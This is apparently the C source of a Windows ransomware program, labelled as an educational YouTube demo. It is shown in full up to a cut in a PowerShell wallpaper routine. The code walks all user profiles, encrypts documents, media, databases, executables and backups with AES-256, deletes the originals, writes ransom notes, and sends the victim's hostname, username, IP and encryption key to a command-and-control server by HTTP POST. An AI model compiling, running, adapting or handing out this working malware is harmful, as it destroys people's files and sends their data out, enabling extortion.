// ransom_windows_ultimate.c - RANSOMWARE EDUCATIVO PARA WINDOWS
// COMPATIBLE CON DESCRIBRADOR - SISTEMA FUNCIONAL PERO DATOS PERDIDOS
// Compilar: x86_64-w64-mingw32-gcc -o ransom_win.exe ransom_windows_ultimate.c -lssl -lcrypto -static -lws2_32 -lshlwapi -lshell32 -lole32 -ladvapi32 -Os -Wl,--subsystem,windows

#define _WIN32_WINNT 0x0600
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <wincrypt.h>
#include <aclapi.h>
#include <accctrl.h>
#include <lmcons.h>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "netapi32.lib")

// --- CONFIGURACIÓN ---
#define MAX_FILE_SIZE_FULL_ENCRYPT (100 * 1024 * 1024) // 100MB
#define PARTIAL_ENCRYPT_BYTES (5 * 1024 * 1024) // 5MB para archivos grandes
#define RANSOM_NOTE_NAME "_READ_ME_TO_RECOVER_.txt"
#define C2_SERVER "192.168.1.131"
#define C2_PORT 5000
#define AES_KEY_SIZE 32
#define IV_SIZE 16

// --- RUTAS CRÍTICAS QUE NO TOCAR (EL SISTEMA DEBE SEGUIR FUNCIONANDO) ---
const char *CRITICAL_SYSTEM_PATHS[] = {
    "C:\\Windows\\System32",
    "C:\\Windows\\SysWOW64",
    "C:\\Windows\\System",
    "C:\\Windows\\WinSxS",
    "C:\\Windows\\Boot",
    "C:\\Windows\\Fonts",
    "C:\\Windows\\Resources",
    "C:\\Windows\\Cursors",
    "C:\\Windows\\Media",
    "C:\\Windows\\Help",
    "C:\\Windows\\INF",
    "C:\\Windows\\Logs",
    "C:\\Windows\\Panther",
    "C:\\Windows\\Prefetch",
    "C:\\Windows\\Temp",
    "C:\\Windows\\Tasks",
    "C:\\Windows\\Web",
    "C:\\Windows\\addins",
    "C:\\Windows\\AppCompat",
    "C:\\Windows\\AppPatch",
    "C:\\Windows\\BitLockerDiscoveryVolumeContents",
    "C:\\Windows\\CSC",
    "C:\\Windows\\Crypto",
    "C:\\Windows\\Downloaded Program Files",
    "C:\\Windows\\Globalization",
    "C:\\Windows\\IME",
    "C:\\Windows\\ImmersiveControlPanel",
    "C:\\Windows\\L2Schemas",
    "C:\\Windows\\LiveKernelReports",
    "C:\\Windows\\ModemLogs",
    "C:\\Windows\\OCR",
    "C:\\Windows\\PLA",
    "C:\\Windows\\Registration",
    "C:\\Windows\\RemotePackages",
    "C:\\Windows\\SchCache",
    "C:\\Windows\\Security",
    "C:\\Windows\\ServiceProfiles",
    "C:\\Windows\\ServiceState",
    "C:\\Windows\\Setup",
    "C:\\Windows\\ShellComponents",
    "C:\\Windows\\ShellExperiences",
    "C:\\Windows\\SKB",
    "C:\\Windows\\SystemApps",
    "C:\\Windows\\Sysnative",
    "C:\\Windows\\TAPI",
    "C:\\Windows\\TextInput",
    "C:\\Windows\\Vss",
    "C:\\Windows\\twain_32",
    "C:\\Windows\\WinStore",
    "C:\\Windows\\XPSViewer",
    NULL
};

// --- ARCHIVOS ESPECÍFICOS QUE DEBEN SEGUIR FUNCIONANDO ---
const char *CRITICAL_SYSTEM_FILES[] = {
    // Kernel y sistema
    "C:\\Windows\\System32\\ntoskrnl.exe",
    "C:\\Windows\\System32\\hal.dll",
    "C:\\Windows\\System32\\bootvid.dll",
    "C:\\Windows\\System32\\kd.dll",
    "C:\\Windows\\System32\\pshed.dll",
    
    // Sistema de arranque
    "C:\\Windows\\Boot\\PCAT\\bootmgr",
    "C:\\Windows\\Boot\\PCAT\\memtest.exe",
    "C:\\Windows\\Boot\\PCAT\\etfsboot.com",
    "C:\\Windows\\Boot\\Fonts\\*",
    
    // Archivos de configuración críticos
    "C:\\Windows\\System32\\config\\*",
    "C:\\Windows\\System32\\drivers\\etc\\hosts",
    "C:\\Windows\\System32\\drivers\\etc\\networks",
    "C:\\Windows\\System32\\drivers\\etc\\protocol",
    "C:\\Windows\\System32\\drivers\\etc\\services",
    
    // Registro
    "C:\\Windows\\System32\\config\\SOFTWARE",
    "C:\\Windows\\System32\\config\\SYSTEM",
    "C:\\Windows\\System32\\config\\SECURITY",
    "C:\\Windows\\System32\\config\\SAM",
    "C:\\Windows\\System32\\config\\DEFAULT",
    
    // Ejecutables críticos del sistema
    "C:\\Windows\\System32\\smss.exe",
    "C:\\Windows\\System32\\csrss.exe",
    "C:\\Windows\\System32\\wininit.exe",
    "C:\\Windows\\System32\\services.exe",
    "C:\\Windows\\System32\\lsass.exe",
    "C:\\Windows\\System32\\svchost.exe",
    "C:\\Windows\\System32\\spoolsv.exe",
    "C:\\Windows\\System32\\taskhost.exe",
    "C:\\Windows\\System32\\dwm.exe",
    "C:\\Windows\\System32\\explorer.exe",
    
    // Consolas y herramientas básicas
    "C:\\Windows\\System32\\cmd.exe",
    "C:\\Windows\\System32\\powershell.exe",
    "C:\\Windows\\System32\\regedit.exe",
    "C:\\Windows\\System32\\taskmgr.exe",
    "C:\\Windows\\System32\\msconfig.exe",
    "C:\\Windows\\System32\\control.exe",
    "C:\\Windows\\System32\\mmc.exe",
    
    // Red y conectividad
    "C:\\Windows\\System32\\drivers\\tcpip.sys",
    "C:\\Windows\\System32\\drivers\\afd.sys",
    "C:\\Windows\\System32\\drivers\\netbt.sys",
    "C:\\Windows\\System32\\winsock.dll",
    "C:\\Windows\\System32\\ws2_32.dll",
    
    // Entrada/Salida
    "C:\\Windows\\System32\\drivers\\disk.sys",
    "C:\\Windows\\System32\\drivers\\ntfs.sys",
    "C:\\Windows\\System32\\drivers\\volmgr.sys",
    "C:\\Windows\\System32\\drivers\\volmgrx.sys",
    
    // DLLs críticas del sistema
    "C:\\Windows\\System32\\kernel32.dll",
    "C:\\Windows\\System32\\user32.dll",
    "C:\\Windows\\System32\\gdi32.dll",
    "C:\\Windows\\System32\\advapi32.dll",
    "C:\\Windows\\System32\\shell32.dll",
    "C:\\Windows\\System32\\ole32.dll",
    "C:\\Windows\\System32\\rpcrt4.dll",
    "C:\\Windows\\System32\\comdlg32.dll",
    "C:\\Windows\\System32\\shlwapi.dll",
    "C:\\Windows\\System32\\msvcrt.dll",
    "C:\\Windows\\System32\\ntdll.dll",
    
    // Para Windows 10/11
    "C:\\Windows\\System32\\Windows.UI.dll",
    "C:\\Windows\\System32\\twinui.dll",
    "C:\\Windows\\System32\\twinui.appcore.dll",
    
    NULL
};

// --- EXTENSIONES QUE SÍ CIFRAR (INCLUYEN .exe, .dll, .bat PERO SOLO EN CARPETAS DE USUARIO) ---
const char *TARGET_EXTENSIONS[] = {
    // DOCUMENTOS
    ".txt", ".doc", ".docx", ".pdf", ".xls", ".xlsx", ".ppt", ".pptx", ".odt", ".rtf",
    ".csv", ".tex", ".md", ".epub", ".mobi", ".chm", ".pages", ".numbers", ".key",
    
    // IMÁGENES
    ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".tiff", ".tif", ".psd", ".ai", ".eps",
    ".svg", ".ico", ".webp", ".heic", ".raw", ".cr2", ".nef", ".orf", ".sr2", ".dng",
    
    // AUDIO/VIDEO
    ".mp3", ".mp4", ".avi", ".mov", ".wmv", ".flv", ".mkv", ".wav", ".aac", ".flac",
    ".ogg", ".webm", ".m4a", ".m4v", ".mpg", ".mpeg", ".3gp", ".mts", ".m2ts", ".ts",
    ".wma", ".wpl", ".mid", ".midi", ".vob", ".swf",
    
    // ARCHIVOS COMPRIMIDOS
    ".zip", ".rar", ".7z", ".tar", ".gz", ".bz2", ".xz", ".tgz", ".z", ".lz", ".lzma",
    ".cab", ".iso", ".img", ".dmg", ".vhd", ".vhdx",
    
    // BASES DE DATOS
    ".sql", ".db", ".sqlite", ".sqlite3", ".mdb", ".accdb", ".dbf", ".frm", ".myd", ".myi",
    ".odb", ".mdf", ".ldf",
    
    // CONFIGURACIÓN
    ".ini", ".cfg", ".conf", ".config", ".properties", ".yml", ".yaml", ".json", ".xml",
    ".toml", ".reg", ".inf",
    
    // CÓDIGO FUENTE
    ".c", ".cpp", ".h", ".hpp", ".py", ".java", ".js", ".php", ".html", ".css", ".rb",
    ".go", ".rs", ".swift", ".kt", ".ts", ".scala", ".pl", ".pm", ".r", ".m", ".f", ".pas",
    ".asm", ".cs", ".vb", ".vbs", ".asp", ".aspx", ".jsp",
    
    // EJECUTABLES Y SCRIPT (¡ESTOS SÍ EN CARPETAS DE USUARIO!)
    ".exe", ".dll", ".sys", ".bat", ".cmd", ".ps1", ".sh", ".bash", ".vbs", ".js",
    ".msi", ".com", ".scr", ".pif",
    
    // VIRTUALIZACIÓN
    ".vmdk", ".vdi", ".qcow2", ".ova", ".ovf", ".vbox", ".vmx", ".nvram",
    
    // BACKUP Y TEMPORALES
    ".bak", ".backup", ".old", ".temp", ".tmp", ".swp", ".swo", ".cache", ".log",
    
    // PROYECTOS
    ".sln", ".csproj", ".vcxproj", ".pbxproj", ".xcodeproj", ".android", ".gradle",
    
    // OFIMÁTICA
    ".one", // OneNote
    ".pst", ".ost", // Outlook
    ".vsd", ".vsdx", // Visio
    ".pub", // Publisher
    
    // JUEGOS
    ".save", ".sav", ".game", ".profile", ".dat", // Archivos de guardado
    
    // OTROS
    ".torrent", ".m3u", ".m3u8", ".pls", ".url", ".webloc", ".lnk",
    
    NULL
};

// --- ESTRUCTURA DE ESTADÍSTICAS ---
typedef struct {
    DWORD total_directories;
    DWORD total_files_found;
    DWORD total_files_encrypted;
    LONGLONG total_bytes_encrypted;
    DWORD files_skipped_system;
    DWORD files_skipped_permission;
    DWORD files_skipped_size;
    DWORD users_affected;
    DWORD files_partially_encrypted;
    char victim_id[64];
    char hostname[MAX_COMPUTERNAME_LENGTH + 1];
    char username[UNLEN + 1];
    char os_version[256];
    char aes_key_hex[65];
    char ip_address[16];
} RansomStats;

// --- VARIABLES GLOBALES ---
RansomStats g_stats;
int g_dry_run = 0;
int g_verbose = 0;
unsigned char g_aes_key[32];

// --- PROTOTIPOS ---
void print_banner();
void initialize_stats();
void generate_aes_key();
void convert_to_hex(unsigned char *data, int len, char *output);
int is_critical_system_path(const char *path);
int is_critical_system_file(const char *path);
int should_encrypt_file(const char *full_path);
int encrypt_file(const char *filepath);
void crawl_directory(const char *path);
void attack_user_profile(const char *username, const char *profile_path);
void attack_all_users();
void create_ransom_notes();
void create_note_in_folder(const char *folder);
int send_stats_to_c2();
void disable_defenses();
void create_wallpaper();
void hide_console();
void self_delete();
void print_final_stats();
char* get_user_folder_path(int csidl);

// =====================================================================
// FUNCIONES PRINCIPALES
// =====================================================================

void print_banner() {
    printf("\n");
    printf("  ######   ######   #######  ######   #######  ##    ##  ######   \n");
    printf(" ##    ## ##    ## ##     ## ##    ## ##     ## ###   ## ##    ##  \n");
    printf(" ##       ##       ##     ## ##       ##     ## ####  ## ##        \n");
    printf("  ######  ##       ##     ## ##       ##     ## ## ## ## ##   #### \n");
    printf("       ## ##       ##     ## ##       ##     ## ##  #### ##    ##  \n");
    printf(" ##    ## ##    ## ##     ## ##    ## ##     ## ##   ### ##    ##  \n");
    printf("  ######   ######   #######  ######   #######  ##    ##  ######   \n");
    printf("\n");
    printf("======================================================================\n");
    printf("         DEMOSTRACION EDUCATIVA - RANSOMWARE PARA WINDOWS\n");
    printf("               (SISTEMA FUNCIONAL, DATOS PERDIDOS)\n");
    printf("======================================================================\n");
    printf("\n");
    
    if (!g_dry_run) {
        printf("[!] ADVERTENCIA: Este software cifrara archivos de usuario\n");
        printf("[!] Solo ejecutar en MAQUINAS VIRTUALES de prueba\n");
        printf("[!] El sistema seguira funcionando, pero los datos se perderan\n");
        printf("\n");
        Sleep(3000);
    }
}

void initialize_stats() {
    ZeroMemory(&g_stats, sizeof(RansomStats));
    
    // Generar ID único
    srand((unsigned int)time(NULL));
    sprintf(g_stats.victim_id, "WIN-%08X-%04X", GetTickCount(), rand() % 0xFFFF);
    
    // Obtener nombre de host
    DWORD size = sizeof(g_stats.hostname);
    GetComputerNameA(g_stats.hostname, &size);
    
    // Obtener nombre de usuario
    size = sizeof(g_stats.username);
    GetUserNameA(g_stats.username, &size);
    
    // Obtener versión de Windows
    OSVERSIONINFOEXA osvi;
    ZeroMemory(&osvi, sizeof(OSVERSIONINFOEXA));
    osvi.dwOSVersionInfoSize = sizeof(OSVERSIONINFOEXA);
    GetVersionExA((OSVERSIONINFOA*)&osvi);
    
    sprintf(g_stats.os_version, "Windows %ld.%ld Build %ld %s", 
            osvi.dwMajorVersion, osvi.dwMinorVersion, osvi.dwBuildNumber,
            osvi.szCSDVersion);
    
    // Obtener IP (simple)
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2,2), &wsaData) == 0) {
        char hostname[256];
        gethostname(hostname, sizeof(hostname));
        struct hostent* host = gethostbyname(hostname);
        if (host && host->h_addr_list[0]) {
            struct in_addr addr;
            memcpy(&addr, host->h_addr_list[0], sizeof(struct in_addr));
            strcpy(g_stats.ip_address, inet_ntoa(addr));
        }
        WSACleanup();
    }
}

void generate_aes_key() {
    HCRYPTPROV hProv;
    if (CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
        CryptGenRandom(hProv, AES_KEY_SIZE, g_aes_key);
        convert_to_hex(g_aes_key, AES_KEY_SIZE, g_stats.aes_key_hex);
        CryptReleaseContext(hProv, 0);
    } else {
        // Fallback: usar tiempo como semilla
        srand((unsigned int)time(NULL));
        for (int i = 0; i < AES_KEY_SIZE; i++) {
            g_aes_key[i] = (unsigned char)(rand() % 256);
        }
        convert_to_hex(g_aes_key, AES_KEY_SIZE, g_stats.aes_key_hex);
    }
}

void convert_to_hex(unsigned char *data, int len, char *output) {
    for (int i = 0; i < len; i++) {
        sprintf(output + (i * 2), "%02x", data[i]);
    }
    output[len * 2] = '\0';
}

// =====================================================================
// FUNCIONES DE VERIFICACIÓN
// =====================================================================

int is_critical_system_path(const char *path) {
    char lower_path[MAX_PATH];
    strcpy(lower_path, path);
    CharLowerA(lower_path);
    
    for (int i = 0; CRITICAL_SYSTEM_PATHS[i] != NULL; i++) {
        char lower_critical[MAX_PATH];
        strcpy(lower_critical, CRITICAL_SYSTEM_PATHS[i]);
        CharLowerA(lower_critical);
        
        if (strstr(lower_path, lower_critical) == lower_path) {
            return 1;
        }
    }
    
    // También excluir unidades que no sean C:
    if (strlen(path) >= 2 && path[1] == ':' && path[0] != 'C' && path[0] != 'c') {
        // Solo atacar C: (sistema) y dejar otras unidades
        // Pero para demostración, atacamos todas excepto A: y B: (floppy)
        if ((path[0] == 'A' || path[0] == 'a' || path[0] == 'B' || path[0] == 'b') && path[1] == ':') {
            return 1;
        }
    }
    
    return 0;
}

int is_critical_system_file(const char *path) {
    char lower_path[MAX_PATH];
    strcpy(lower_path, path);
    CharLowerA(lower_path);
    
    for (int i = 0; CRITICAL_SYSTEM_FILES[i] != NULL; i++) {
        char lower_critical[MAX_PATH];
        strcpy(lower_critical, CRITICAL_SYSTEM_FILES[i]);
        CharLowerA(lower_critical);
        
        // Manejar comodines
        if (strstr(lower_critical, "*")) {
            // Simple wildcard matching
            char pattern[MAX_PATH];
            strcpy(pattern, lower_critical);
            char *star = strchr(pattern, '*');
            if (star) {
                *star = '\0';
                if (strstr(lower_path, pattern) == lower_path) {
                    return 1;
                }
            }
        } else if (strcmp(lower_path, lower_critical) == 0) {
            return 1;
        }
    }
    
    return 0;
}

int should_encrypt_file(const char *full_path) {
    // No cifrar si ya está cifrado
    if (strstr(full_path, ".encrypted") != NULL) {
        return 0;
    }
    
    // No cifrar rutas críticas del sistema
    if (is_critical_system_path(full_path)) {
        g_stats.files_skipped_system++;
        if (g_verbose) {
            printf("    [SKIP SYSTEM PATH] %s\n", full_path);
        }
        return 0;
    }
    
    // No cifrar archivos críticos específicos
    if (is_critical_system_file(full_path)) {
        g_stats.files_skipped_system++;
        if (g_verbose) {
            printf("    [SKIP CRITICAL FILE] %s\n", full_path);
        }
        return 0;
    }
    
    // Obtener extensión
    const char *ext = strrchr(full_path, '.');
    if (!ext) {
        // Archivos sin extensión: solo si son pequeños y no en system32
        WIN32_FILE_ATTRIBUTE_DATA fileAttr;
        if (GetFileAttributesExA(full_path, GetFileExInfoStandard, &fileAttr)) {
            LARGE_INTEGER size;
            size.HighPart = fileAttr.nFileSizeHigh;
            size.LowPart = fileAttr.nFileSizeLow;
            
            if (size.QuadPart < 10 * 1024 * 1024) { // Menos de 10MB
                // Verificar que no sea ejecutable por atributos
                DWORD attrs = GetFileAttributesA(full_path);
                if (!(attrs & FILE_ATTRIBUTE_DIRECTORY)) {
                    // No es directorio, cifrarlo
                    return 1;
                }
            }
        }
        return 0;
    }
    
    // Verificar si la extensión está en la lista blanca
    for (int i = 0; TARGET_EXTENSIONS[i] != NULL; i++) {
        if (_stricmp(ext, TARGET_EXTENSIONS[i]) == 0) {
            return 1;
        }
    }
    
    return 0;
}

// =====================================================================
// FUNCIÓN DE CIFRADO (COMPATIBLE CON TU DESCRIBRADOR)
// =====================================================================

int encrypt_file(const char *filepath) {
    if (g_dry_run) {
        printf("    [WOULD ENCRYPT] %s\n", filepath);
        g_stats.total_files_encrypted++;
        return 1;
    }
    
    HANDLE hFile = CreateFileA(filepath, GENERIC_READ | GENERIC_WRITE, 
                               0, NULL, OPEN_EXISTING, 
                               FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        g_stats.files_skipped_permission++;
        return 0;
    }
    
    // Obtener tamaño
    LARGE_INTEGER fileSize;
    GetFileSizeEx(hFile, &fileSize);
    
    // Decidir cifrado completo o parcial
    LONGLONG bytes_to_encrypt = fileSize.QuadPart;
    int is_partial = 0;
    
    if (fileSize.QuadPart > MAX_FILE_SIZE_FULL_ENCRYPT) {
        bytes_to_encrypt = PARTIAL_ENCRYPT_BYTES;
        is_partial = 1;
        g_stats.files_partially_encrypted++;
    }
    
    // Leer datos
    BYTE *buffer = (BYTE*)malloc((size_t)bytes_to_encrypt);
    if (!buffer) {
        CloseHandle(hFile);
        return 0;
    }
    
    DWORD bytesRead;
    if (!ReadFile(hFile, buffer, (DWORD)bytes_to_encrypt, &bytesRead, NULL)) {
        free(buffer);
        CloseHandle(hFile);
        return 0;
    }
    
    // Generar IV aleatorio
    BYTE iv[IV_SIZE];
    HCRYPTPROV hProv;
    CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT);
    CryptGenRandom(hProv, IV_SIZE, iv);
    
    // Cifrar con AES-256-CBC (compatible con OpenSSL)
    // Usamos CryptoAPI para simplicidad, aunque no es idéntico a OpenSSL
    HCRYPTKEY hKey;
    HCRYPTHASH hHash;
    
    CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash);
    CryptHashData(hHash, g_aes_key, AES_KEY_SIZE, 0);
    CryptDeriveKey(hProv, CALG_AES_256, hHash, 0, &hKey);
    
    // Configurar modo CBC
    DWORD mode = CRYPT_MODE_CBC;
    CryptSetKeyParam(hKey, KP_MODE, (BYTE*)&mode, 0);
    CryptSetKeyParam(hKey, KP_IV, iv, 0);
    
    // Cifrar
    DWORD encrypted_len = (DWORD)bytes_to_encrypt;
    CryptEncrypt(hKey, 0, TRUE, 0, buffer, &encrypted_len, (DWORD)bytes_to_encrypt);
    
    // Escribir archivo cifrado (formato compatible con tu descifrador)
    char encrypted_path[MAX_PATH + 10];
    sprintf(encrypted_path, "%s.encrypted", filepath);
    
    HANDLE hOut = CreateFileA(encrypted_path, GENERIC_WRITE, 0, NULL, 
                              CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hOut == INVALID_HANDLE_VALUE) {
        free(buffer);
        CryptDestroyKey(hKey);
        CryptDestroyHash(hHash);
        CryptReleaseContext(hProv, 0);
        CloseHandle(hFile);
        return 0;
    }
    
    // Escribir en formato: [IV(16)][TamañoOriginal(8)][EsParcial(8)][DatosCifrados]
    DWORD written;
    
    // 1. Escribir IV
    WriteFile(hOut, iv, IV_SIZE, &written, NULL);
    
    // 2. Escribir metadatos (igual que Linux)
    LONGLONG metadata[2];
    metadata[0] = fileSize.QuadPart;    // Tamaño original
    metadata[1] = is_partial ? 1 : 0;   // Es parcial
    
    WriteFile(hOut, metadata, sizeof(metadata), &written, NULL);
    
    // 3. Escribir datos cifrados
    WriteFile(hOut, buffer, encrypted_len, &written, NULL);
    
    // Limpiar
    CloseHandle(hOut);
    free(buffer);
    CryptDestroyKey(hKey);
    CryptDestroyHash(hHash);
    CryptReleaseContext(hProv, 0);
    CloseHandle(hFile);
    
    // Eliminar original
    DeleteFileA(filepath);
    
    // Actualizar estadísticas
    g_stats.total_files_encrypted++;
    g_stats.total_bytes_encrypted += bytes_to_encrypt;
    
    if (g_verbose && g_stats.total_files_encrypted % 10 == 0) {
        printf("    [%d] %s -> %s\n", g_stats.total_files_encrypted, 
               filepath, encrypted_path);
    }
    
    return 1;
}

// =====================================================================
// RECORRIDO DE DIRECTORIOS
// =====================================================================

void crawl_directory(const char *path) {
    char search_path[MAX_PATH];
    sprintf(search_path, "%s\\*", path);
    
    WIN32_FIND_DATAA findData;
    HANDLE hFind = FindFirstFileA(search_path, &findData);
    
    if (hFind == INVALID_HANDLE_VALUE) {
        return;
    }
    
    do {
        // Saltar . y ..
        if (strcmp(findData.cFileName, ".") == 0 || 
            strcmp(findData.cFileName, "..") == 0) {
            continue;
        }
        
        char full_path[MAX_PATH];
        sprintf(full_path, "%s\\%s", path, findData.cFileName);
        
        if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            // Es directorio
            g_stats.total_directories++;
            
            // No entrar en directorios ocultos o del sistema
            if (!(findData.dwFileAttributes & (FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM))) {
                crawl_directory(full_path);
            }
        } else {
            // Es archivo
            g_stats.total_files_found++;
            
            if (should_encrypt_file(full_path)) {
                encrypt_file(full_path);
            }
        }
    } while (FindNextFileA(hFind, &findData));
    
    FindClose(hFind);
}

// =====================================================================
// ATAQUE A USUARIOS
// =====================================================================

void attack_user_profile(const char *username, const char *profile_path) {
    printf("    [>] Atacando usuario: %s\n", username);
    printf("        Ruta: %s\n", profile_path);
    
    // Directorios clave a atacar (igual que en Linux)
    const char *user_folders[] = {
        "Desktop",
        "Documents",
        "Downloads", 
        "Pictures",
        "Videos",
        "Music",
        "OneDrive",
        "Favorites",
        "Contacts",
        "Searches",
        "Links",
        "Saved Games",
        "AppData\\Local",
        "AppData\\Roaming",
        NULL
    };
    
    for (int i = 0; user_folders[i] != NULL; i++) {
        char folder_path[MAX_PATH];
        sprintf(folder_path, "%s\\%s", profile_path, user_folders[i]);
        
        if (PathFileExistsA(folder_path) && 
            GetFileAttributesA(folder_path) & FILE_ATTRIBUTE_DIRECTORY) {
            if (g_verbose) {
                printf("        -> %s\n", user_folders[i]);
            }
            crawl_directory(folder_path);
        }
    }
    
    // También atacar el perfil raíz
    crawl_directory(profile_path);
    
    g_stats.users_affected++;
}

void attack_all_users() {
    printf("[*] Buscando perfiles de usuario...\n");
    
    // Atacar perfiles en C:\Users
    char users_path[MAX_PATH] = "C:\\Users";
    crawl_directory(users_path);
    
    // También atacar AppData de usuarios
    char search_path[MAX_PATH];
    sprintf(search_path, "%s\\*", users_path);
    
    WIN32_FIND_DATAA findData;
    HANDLE hFind = FindFirstFileA(search_path, &findData);
    
    if (hFind != INVALID_HANDLE_VALUE) {
        do {
            if (strcmp(findData.cFileName, ".") == 0 || 
                strcmp(findData.cFileName, "..") == 0 ||
                strcmp(findData.cFileName, "Public") == 0 ||
                strcmp(findData.cFileName, "Default") == 0 ||
                strcmp(findData.cFileName, "All Users") == 0) {
                continue;
            }
            
            if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                char user_path[MAX_PATH];
                sprintf(user_path, "%s\\%s", users_path, findData.cFileName);
                attack_user_profile(findData.cFileName, user_path);
            }
        } while (FindNextFileA(hFind, &findData));
        FindClose(hFind);
    }
}

// =====================================================================
// NOTAS DE RESCATE
// =====================================================================

void create_note_in_folder(const char *folder) {
    char note_path[MAX_PATH];
    sprintf(note_path, "%s\\%s", folder, RANSOM_NOTE_NAME);
    
    FILE *note = fopen(note_path, "w");
    if (!note) return;
    
    fprintf(note, "╔══════════════════════════════════════════════════════════════════╗\n");
    fprintf(note, "║                    ¡TUS ARCHIVOS HAN SIDO CIFRADOS!             ║\n");
    fprintf(note, "╚══════════════════════════════════════════════════════════════════╝\n\n");
    
    fprintf(note, "Todos tus archivos personales han sido cifrados con AES-256-CBC.\n");
    fprintf(note, "Esto incluye documentos, fotos, videos, música y configuraciones.\n\n");
    
    fprintf(note, "TU SISTEMA OPERATIVO SIGUE FUNCIONANDO\n");
    fprintf(note, "Puedes usar Windows, navegar por internet, etc.\n");
    fprintf(note, "Pero tus archivos personales están bloqueados.\n\n");
    
    fprintf(note, "INFORMACIÓN DE TU SISTEMA:\n");
    fprintf(note, "  • ID de víctima: %s\n", g_stats.victim_id);
    fprintf(note, "  • Computadora: %s\n", g_stats.hostname);
    fprintf(note, "  • Usuario: %s\n", g_stats.username);
    fprintf(note, "  • Windows: %s\n", g_stats.os_version);
    fprintf(note, "  • Archivos cifrados: %d\n", g_stats.total_files_encrypted);
    fprintf(note, "  • Datos afectados: %.2f MB\n", 
            (double)g_stats.total_bytes_encrypted / (1024*1024));
    
    fprintf(note, "\n⚠️  ESTO ES UNA DEMOSTRACIÓN EDUCATIVA PARA YOUTUBE:\n");
    fprintf(note, "   • Proyecto educativo sobre ciberseguridad\n");
    fprintf(note, "   • Sistema operativo: PRESERVADO (funcional)\n");
    fprintf(note, "   • Para recuperar archivos: ejecuta decrypt_win.exe\n");
    fprintf(note, "   • Clave AES: %s\n", g_stats.aes_key_hex);
    
    fprintf(note, "\n🎓 APRENDIZAJE:\n");
    fprintf(note, "   • Así funciona ransomware REAL como LockBit, BlackCat\n");
    fprintf(note, "   • Tu sistema puede funcionar pero tus datos se pierden\n");
    fprintf(note, "   • La clave es tener BACKUPS frecuentes\n");
    
    fprintf(note, "\n🔗 CÓDIGO FUENTE (para estudiantes):\n");
    fprintf(note, "   GitHub: [TU_REPOSITORIO_GITHUB]\n");
    
    fprintf(note, "\n%s", ctime(&(time_t){time(NULL)}));
    
    fclose(note);
    
    // Hacerlo de solo lectura
    SetFileAttributesA(note_path, FILE_ATTRIBUTE_READONLY);
}

void create_ransom_notes() {
    printf("[*] Creando notas de rescate...\n");
    
    // En escritorio de todos los usuarios
    char desktop[MAX_PATH];
    if (SHGetSpecialFolderPathA(NULL, desktop, CSIDL_DESKTOP, FALSE)) {
        create_note_in_folder(desktop);
    }
    
    // En C:\ (raíz)
    create_note_in_folder("C:\\");
    
    // En carpeta de usuario actual
    char user_profile[MAX_PATH];
    if (SHGetSpecialFolderPathA(NULL, user_profile, CSIDL_PROFILE, FALSE)) {
        create_note_in_folder(user_profile);
    }
}

// =====================================================================
// COMUNICACIÓN CON C&C
// =====================================================================

int send_stats_to_c2() {
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2,2), &wsaData) != 0) {
        return 0;
    }
    
    SOCKET sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == INVALID_SOCKET) {
        WSACleanup();
        return 0;
    }
    
    struct sockaddr_in server;
    server.sin_family = AF_INET;
    server.sin_port = htons(C2_PORT);
    server.sin_addr.s_addr = inet_addr(C2_SERVER);
    
    if (connect(sock, (struct sockaddr*)&server, sizeof(server)) == SOCKET_ERROR) {
        closesocket(sock);
        WSACleanup();
        return 0;
    }
    
    // Crear JSON
    char json[2048];
    sprintf(json,
        "{\"victim_id\":\"%s\","
        "\"hostname\":\"%s\","
        "\"username\":\"%s\","
        "\"os\":\"%s\","
        "\"ip\":\"%s\","
        "\"files_encrypted\":%lu,"
        "\"bytes_affected\":%lld,"
        "\"aes_key\":\"%s\","
        "\"platform\":\"windows\"}",
        g_stats.victim_id,
        g_stats.hostname,
        g_stats.username,
        g_stats.os_version,
        g_stats.ip_address,
        g_stats.total_files_encrypted,
        g_stats.total_bytes_encrypted,
        g_stats.aes_key_hex
    );
    
    // Enviar HTTP POST
    char request[4096];
    sprintf(request,
        "POST /api/activate HTTP/1.1\r\n"
        "Host: %s:%d\r\n"
        "Content-Type: application/json\r\n"
        "Content-Length: %d\r\n"
        "Connection: close\r\n"
        "\r\n"
        "%s",
        C2_SERVER, C2_PORT,
        (int)strlen(json),
        json
    );
    
    send(sock, request, strlen(request), 0);
    
    // Leer respuesta (opcional)
    char response[1024];
    recv(sock, response, sizeof(response), 0);
    
    closesocket(sock);
    WSACleanup();
    
    return 1;
}

// =====================================================================
// EFECTOS VISUALES
// =====================================================================

void create_wallpaper() {
    // Crear wallpaper rojo con texto
    char cmd[512];
    sprintf(cmd, 
        "powershell -Command \""
        "$bmp = New-Object System.Drawing.Bitmap(1920,1080);"
        "$g = [System.Drawing.Graphics]::FromImage($bmp);"
        "$g.Clear([System.Drawing.Color]::FromArgb(255,50,0,0));"
        "$font = New-Object System.Drawing.Font('Arial',72,[System.Drawing.FontStyle]::Bold);"
        "$brush = [System.Drawing.Brushes]::White;"
        "$g.DrawString('ARCHIVOS CIFRADOS', $font, $brush, 100, 400);"
        "$font = New-Object System.Drawing.Font('Arial',36,[System.Drawing.FontStyle]::Regular);"
        "$g.DrawString('Sistema operativo: FUNCIONAL', $font, $brush, 100, 500);"
        "$g.DrawString('Datos personales: PERDIDOS', $font, $brush, 100, 550);"
